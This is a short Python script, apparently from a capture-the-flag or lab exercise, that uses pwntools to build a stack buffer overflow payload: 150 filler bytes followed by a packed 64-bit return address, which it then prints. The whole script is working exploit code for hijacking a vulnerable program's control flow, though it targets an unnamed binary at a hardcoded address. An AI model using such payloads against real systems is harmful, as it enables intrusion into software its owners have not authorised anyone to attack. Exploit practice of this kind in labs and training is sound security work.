from pwn import *
from pwn import p64, p32

def generate_payload():

    buffer_size =  150

    payload = b'A' * buffer_size + p64(0x0000555555555213)
    return payload
a = generate_payload()
print(a)